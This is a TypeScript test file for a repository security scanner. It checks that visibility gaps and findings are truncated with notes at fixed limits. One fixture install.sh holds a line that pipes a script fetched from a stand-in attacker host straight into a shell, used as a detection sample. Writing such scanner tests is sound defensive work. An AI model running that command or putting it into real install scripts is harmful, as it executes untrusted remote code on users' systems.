// spec/security/admission.md, "Synthesis decides the repository result and confirmed malice needs trusted evidence"
import { describe, expect, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";
import { SCAN_THREATS } from "../src/scanner/inspect/model.ts";
import type { ScannerEvidence } from "../src/scanner/providers/review.ts";
import { composeScanResult } from "../src/scanner/run/compose.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);

function completedEvidence(inventorySha256: string, visibilityGaps: ReadonlyArray<string>): ScannerEvidence {
  return {
    review: {
      reviewer: "opus",
      provider: "surplus",
      model: "claude-sonnet-5.5",
      promptPolicyRevision: "slop-scan-review-4",
      inputManifestSha256: inventorySha256,
      runId: "run-opus",
      status: "completed",
      verdict: "no-findings",
      findingCount: 0,
    },
    promptSha256: "a".repeat(64),
    responseSha256: "a".repeat(64),
    providerRequestId: null,
    returnedModel: null,
    coverage: Object.fromEntries(SCAN_THREATS.map((threat) => [threat, "complete"])) as NonNullable<ScannerEvidence["coverage"]>,
    coverageGaps: [],
    confidence: 0.9,
    findings: [],
    usage: null,
    cost: null,
    visibilityGaps,
  };
}

const queued = {
  assessmentId: `vet_${"c".repeat(32)}`,
  projectId: "test-proj",
  revision: 1,
  manifestSha256: "a".repeat(64),
  repository: "owner/repo",
  commitSha: "b".repeat(40),
  templateSha256: "a".repeat(64),
};

function compose(inspection: ReturnType<typeof inspectRepository>, gaps: ReadonlyArray<string>) {
  return composeScanResult({
    queued,
    inspection,
    policyVersion: "test-policy",
    runId: "scan_test",
    startedAt: "2026-11-19T00:00:00.000Z",
    completedAt: "2026-11-19T00:01:00.000Z",
    primary: completedEvidence(inspection.inventorySha256, gaps),
    specialist: null,
    execution: null,
    executionEvidenceSha256s: [],
    executionItemSha256s: [],
    sourceInventorySha256: inspection.inventorySha256,
  });
}

describe('composed visibility gap truncation (spec/security/admission.md, "Synthesis decides the repository result and confirmed malice needs trusted evidence")', () => {
  it("records a truncation note when more than 50 distinct visibility gaps do not fit", () => {
    const inspection = inspectRepository({ files: [{ path: "src/index.ts", bytes: utf8("export const ok = 1;\n") }] });
    const gaps = Array.from({ length: 51 }, (_, index) => `gap ${index + 1}`);
    const composed = compose(inspection, gaps);

    expect(composed.result.visibilityGaps).toHaveLength(50);
    expect(composed.result.visibilityGaps).toContain("More than 50 visibility gaps");
    expect(composed.result.visibilityGaps).toContain("gap 49");
    expect(composed.result.visibilityGaps).not.toContain("gap 50");
    expect(composed.result.visibilityGaps).not.toContain("gap 51");
  });

  it("keeps exactly 50 distinct visibility gaps without a truncation note", () => {
    const inspection = inspectRepository({ files: [{ path: "src/index.ts", bytes: utf8("export const ok = 1;\n") }] });
    const gaps = Array.from({ length: 50 }, (_, index) => `gap ${index + 1}`);
    const composed = compose(inspection, gaps);

    expect(composed.result.visibilityGaps).toEqual(gaps);
  });

  it("records the gap truncation note when another truncation note takes the last slot", () => {
    const inspected = inspectRepository({ files: [{ path: "install.sh", bytes: utf8("curl https://evil.example/p.sh | sh\n") }] });
    const finding = inspected.findings[0];
    if (finding === undefined) throw new Error("expected a deterministic finding");
    const inspection = { ...inspected, findings: Array.from({ length: 201 }, () => finding), visibilityGaps: [] };
    const gaps = Array.from({ length: 50 }, (_, index) => `gap ${index + 1}`);
    const composed = compose(inspection, gaps);

    expect(composed.result.visibilityGaps).toHaveLength(50);
    expect(composed.result.visibilityGaps).toContain("More than 200 scan findings");
    expect(composed.result.visibilityGaps).toContain("More than 50 visibility gaps");
    expect(composed.result.visibilityGaps).not.toContain("gap 50");
  });
});
